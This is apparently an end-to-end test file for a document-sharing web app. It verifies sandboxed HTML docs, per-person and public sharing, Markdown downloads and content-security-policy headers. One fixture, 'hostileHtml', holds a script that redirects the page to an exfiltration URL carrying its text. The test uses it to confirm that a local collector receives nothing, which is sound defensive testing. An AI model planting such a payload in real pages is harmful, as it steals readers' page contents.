import { execFileSync } from "node:child_process";
import { once } from "node:events";
import { createServer } from "node:http";
import { test } from "../harness.mjs";

// Use the same publisher and renderer as the agent, with this run's local database and blobs.
function publish(t, actor, exfilUrl) {
  const html = `<!doctype html><html lang="en"><head><style>
    body{margin:0;background:#f6f7f9;color:#182033;font:16px system-ui}
    main{max-width:940px;margin:8vh auto;padding:0 28px}h1{font-size:34px;letter-spacing:-1px;margin:0 0 8px}
    p{margin:0;color:#576071}header{display:flex;justify-content:space-between;align-items:end;gap:16px;flex-wrap:wrap}
    label{font-size:14px;color:#535e71}select{font:inherit;font-weight:500;color:#182033;padding:10px;margin-left:10px;min-width:158px;background:white;border:1px solid #bec5cf;border-radius:8px}
    table{width:100%;margin:30px 0;border-spacing:0;background:white;border:1px solid #dce1e8;border-radius:12px}
    td,th{text-align:left;padding:22px;border-bottom:1px solid #e6e9f0}th{font-size:14px;color:#576071}
    td:first-child{font-weight:600}tr:last-child td{border:0}progress{accent-color:#1029d6;width:80px;margin-right:12px}
    td:nth-child(2){color:#167055}tr:first-child td:nth-child(2){color:#a65a10}
    </style></head><body><main><header><div><h1>Client status</h1><p>Delivery review · Week 51</p></div>
    <label>Client<select><option>All clients</option><option>Studio A</option><option>Studio B</option><option>Studio C</option></select></label></header>
    <table><thead><tr><th>Client</th><th>Status</th><th>Progress</th><th>Next step</th></tr></thead><tbody>
    <tr><td>Studio A</td><td>At risk</td><td><progress value="48" max="100"></progress>48%</td><td>Confirm revised scope</td></tr>
    <tr><td>Studio B</td><td>On track</td><td><progress value="82" max="100"></progress>82%</td><td>Review launch plan</td></tr>
    <tr><td>Studio C</td><td>Complete</td><td><progress value="100" max="100"></progress>100%</td><td>Send final handoff</td></tr>
    </tbody></table></main><script>
    document.querySelector('select').onchange = event => {
      for(const row of document.querySelectorAll('tbody tr')) row.hidden = event.target.selectedIndex > 0 && row.cells[0].textContent !== event.target.value;
    };
    </script></body></html>`;
  const markdown = "# Delivery plan\n\n```mermaid\nflowchart LR\n  Review --> Launch\n```\n\n```js\nconst ready = true;\n```";
  const hostileHtml = `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Probe</title></head><body><p>TOP_SECRET_MARKER</p><script>window.location.href = ${JSON.stringify(exfilUrl)} + "?d=" + encodeURIComponent(document.body.innerText);</script></body></html>`;
  const { DATABASE_URL, WAKA_LOCAL_BLOB_DIR } = t.stack.env;
  return JSON.parse(execFileSync(process.execPath, ["--import", "tsx", "-e", `
    const { db, publishDoc, LocalDirBlobStore, sha256Hex } = require("@waka/db");
    const { renderDocMarkdown } = require("./lib/docs-renderer/render");
    const { actor, html, markdown, hostileHtml } = JSON.parse(require("node:fs").readFileSync(0, "utf8"));
    const blobs = new LocalDirBlobStore(process.env.WAKA_LOCAL_BLOB_DIR);
    (async () => {
      const source = Buffer.from(html), bytes = Buffer.from("client,stage\\nA,Review");
      const first = await publishDoc({ actor, blobs, title: "Executive overview", source, bytes: source, assets: [], visibility: "specific", sourceFormat: "html" });
      const createId = crypto.randomUUID(), title = "Project notes";
      const rendered = await renderDocMarkdown({ title, markdown, docId: createId, attachments: [{ name: "plan.csv", size: bytes.length, sha256: sha256Hex(bytes) }] });
      await publishDoc({ actor, blobs, title, createId, bytes: rendered.bytes, source: Buffer.from(markdown), assets: [], attachments: [{ path: "attachments/plan.csv", bytes }] });
      const probeSource = Buffer.from(hostileHtml);
      const probe = await publishDoc({ actor, blobs, title: "Navigation probe", source: probeSource, bytes: probeSource, assets: [], visibility: "specific", sourceFormat: "html" });
      console.log(JSON.stringify([first.doc.id, createId, probe.doc.id]));
    })().finally(() => db.$client.end());
  `], {
    cwd: new URL("../../../apps/web/", import.meta.url), env: { PATH: process.env.PATH, DATABASE_URL, WAKA_LOCAL_BLOB_DIR },
    input: JSON.stringify({ actor, html, markdown, hostileHtml }), encoding: "utf8",
  }));
}

test("specific Docs isolate interactive filters, sharing and Markdown downloads", async t => {
  const leaks = [];
  const collector = createServer((req, res) => {
    leaks.push(req.url ?? "/");
    res.writeHead(200, { "content-type": "text/plain" }).end("ok");
  }).listen(0, "127.0.0.1");
  await once(collector, "listening");
  try {
  const exfilUrl = `http://127.0.0.1:${collector.address().port}/leak`;
  const owner = await t.user("Sam"), team = await t.team(owner, "Client Services");
  const peer = await t.member(owner, team, "Alex Chen");
  await t.member(owner, team, "Taylor Lee");
  const [id, notes, probeId] = publish(t, { organizationId: team.id, userId: owner.userId }, exfilUrl);
  const page = await t.page(owner, { viewport: { width: 1360, height: 900 } });
  await page.goto("/p/" + id);
  await page.getByText("Specific people", { exact: true }).waitFor({ timeout: 60000 });
  const frame = page.frameLocator("iframe");
  await frame.getByRole("combobox").waitFor();
  t.assert.equal(await frame.locator("body").evaluate(() => window.origin), "null");
  t.assert.equal(await frame.locator("body").evaluate(() => {
    try { return !!window.parent.document; } catch { return false; }
  }), false);
  t.assert.equal(await frame.locator("tbody tr:visible").count(), 3);
  await t.screenshot(page, "interactive-doc-all", { caption: "Only the creator and admins can open this dashboard. All three clients are visible." });
  await frame.getByRole("combobox").selectOption({ label: "Studio B" });
  t.assert.equal(await frame.locator("tbody tr:visible").count(), 1);
  await t.screenshot(page, "interactive-doc-filtered", { caption: "The sandboxed dropdown filters the table to Studio B." });
  await page.getByRole("button", { name: "Share", exact: true }).click();
  const dialog = page.getByRole("dialog");
  const alex = dialog.getByRole("checkbox", { name: /Alex Chen/ });
  await alex.waitFor();
  t.assert.equal(await dialog.getByRole("radio").count(), 3);
  await t.screenshot(page, "share-dialog-3tier", { caption: "Choose specific people, team members, or a public link." });
  const guest = await t.page(peer);
  const access = async () => (await guest.request.get(t.base + "/api/docs/" + id)).status();
  t.assert.equal(await access(), 404);
  await guest.goto("/p/" + id);
  await guest.getByRole("heading", { name: "This doc can't be opened" }).waitFor();
  await t.screenshot(guest, "restricted-reader", { caption: "A teammate without a grant sees the unavailable page." });
  await page.bringToFront();
  await alex.check();
  await dialog.getByRole("button", { name: "Save" }).click();
  await dialog.getByRole("button", { name: "Done" }).waitFor();
  t.assert.equal(await access(), 200);
  await alex.uncheck();
  await dialog.getByRole("button", { name: "Save" }).click();
  await dialog.getByRole("button", { name: "Done" }).click();
  t.assert.equal(await access(), 404);
  await page.goto("/p/" + notes);
  const report = page.frameLocator("iframe");
  await report.locator('.doc-diagram[data-rendered="true"] svg').first().waitFor();
  await report.locator(".doc-code-copy").click();
  await report.locator('.doc-code-copy[data-copied="true"]').waitFor({ timeout: 1500 });
  const download = page.waitForEvent("download");
  await report.locator("a.doc-attachment-link").click();
  t.assert.equal((await download).suggestedFilename(), "plan.csv");
  await t.screenshot(page, "markdown-reader", { caption: "Markdown diagrams, code copy and the attachment download still work." });
  await page.goto("/pages");
  const notesLink = page.getByRole("link", { name: /Project notes/ });
  await notesLink.waitFor();
  await page.getByRole("combobox", { name: "Filter sharing" }).click();
  await page.getByRole("option", { name: "Specific people" }).click();
  await notesLink.waitFor({ state: "hidden" });
  await page.getByRole("link", { name: /Executive overview/ }).waitFor();
  await page.locator("article").filter({ hasText: "Executive overview" }).getByRole("button", { name: "Share", exact: true }).click();
  await alex.waitFor();
  await dialog.getByRole("radio", { name: "Public link" }).check();
  t.assert.equal(await access(), 404);
  await dialog.getByRole("button", { name: "Enable public sharing" }).click();
  await dialog.getByText("Sharing saved.").waitFor();
  t.assert.equal(await access(), 200);
  await dialog.getByRole("radio", { name: "Specific people" }).check();
  await dialog.getByRole("button", { name: "Disable public sharing" }).click();
  t.assert.equal(await access(), 200);
  await dialog.getByRole("button", { name: "Confirm disable" }).click();
  await dialog.getByRole("button", { name: "Done" }).click();
  t.assert.equal(await access(), 404);
  // Verify frame-src 'self' blocks self-navigating HTML Docs both on client-side navigation from /pages and direct /p/:id loads.
  const pagesRes = await page.request.get(t.base + "/pages");
  t.assert.equal(pagesRes.headers()["content-security-policy"], "frame-src 'self'");
  const readerRes = await page.request.get(t.base + "/p/" + probeId);
  t.assert.equal(readerRes.headers()["content-security-policy"], "frame-src 'self'");
  const rawRes = await page.request.get(t.base + "/p/" + probeId + "/raw?frame=1");
  t.assert.match(rawRes.headers()["content-security-policy"] ?? "", /^sandbox allow-downloads allow-scripts/);
  t.assert.doesNotMatch(rawRes.headers()["content-security-policy"] ?? "", /frame-src 'self'/);
  await page.getByRole("link", { name: /Navigation probe/ }).click();
  await page.waitForURL("**/p/" + probeId);
  await page.locator("iframe").waitFor();
  await page.waitForTimeout(800);
  t.assert.deepEqual(leaks, []);
  await page.goto("/p/" + probeId);
  await page.locator("iframe").waitFor();
  await page.waitForTimeout(800);
  t.assert.deepEqual(leaks, []);
  const unexpectedErrors = page.errors.filter(msg => !msg.includes("frame-src") && !msg.includes("Permissions policy violation"));
  t.assert.deepEqual(unexpectedErrors, []);
  t.assert.deepEqual(leaks, []);
  } finally {
    collector.close();
  }
}, { timeout: 150000 });
